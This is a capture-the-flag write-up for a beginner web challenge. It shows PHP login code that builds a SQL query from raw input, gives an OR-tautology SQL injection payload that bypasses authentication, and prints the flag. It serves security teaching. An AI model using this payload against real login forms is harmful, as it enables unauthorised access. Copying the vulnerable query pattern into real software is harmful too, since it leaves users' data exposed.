# Level 0x9 – I hate DBMS

**Category:** Web
**Vulnerability:** SQL Injection (SQLi) – Authentication Bypass
**Difficulty:** Beginner

## Overview

The challenge presents a login page asking for a username and password.

The page also provides a View Source option, which reveals the PHP code responsible for handling authentication.

## Approach

1. Open the Level 0x9 challenge.
2. Notice the username and password fields.
3. Inspect the PHP source code using View Source.
4. Identify how the application constructs its SQL query.

The vulnerable code is:

```php
$query = mysqli_query($con,
    "SELECT * FROM user WHERE username='".$user."' AND password='".$pass."'");
```

The application directly concatenates user-supplied input into the SQL query without using prepared statements.

## Finding the Flag

We can exploit this using a basic SQL Injection technique called **OR-based tautology**.

Enter the following payload in the username field:

```sql
' OR '1'='1' -- 
```

Enter any value in the password field.

The injected query becomes:

```sql
SELECT * FROM user
WHERE username='' OR '1'='1' -- ' AND password='anything';
```

**Why does this work?**

- `'1'='1'` is always TRUE.
- `OR` makes the overall WHERE condition TRUE.
- `-- ` comments out the remaining SQL query, including the password condition.

Since the condition evaluates to TRUE, the application may return a database record and allow authentication to be bypassed.

If the login succeeds, the application displays the flag.

## Vulnerability Explanation

**Vulnerability:** SQL Injection (SQLi)
**Technique:** OR-based Tautology / Authentication Bypass
**CWE:** CWE-89 (Improper Neutralization of Special Elements used in an SQL Command)

The application directly inserts user input into an SQL query. An attacker can manipulate the query by supplying specially crafted SQL statements.

By injecting an always-true condition, the attacker can bypass the intended username and password verification.

## Flag

```text
oswap{8aa6521d22125e999aa5794b3132452f}
```

## Key Takeaways

- SQL Injection occurs when user input is improperly incorporated into SQL queries.
- An OR-based tautology can be used to bypass login authentication.
- Prepared statements and parameterized queries help prevent SQL Injection.
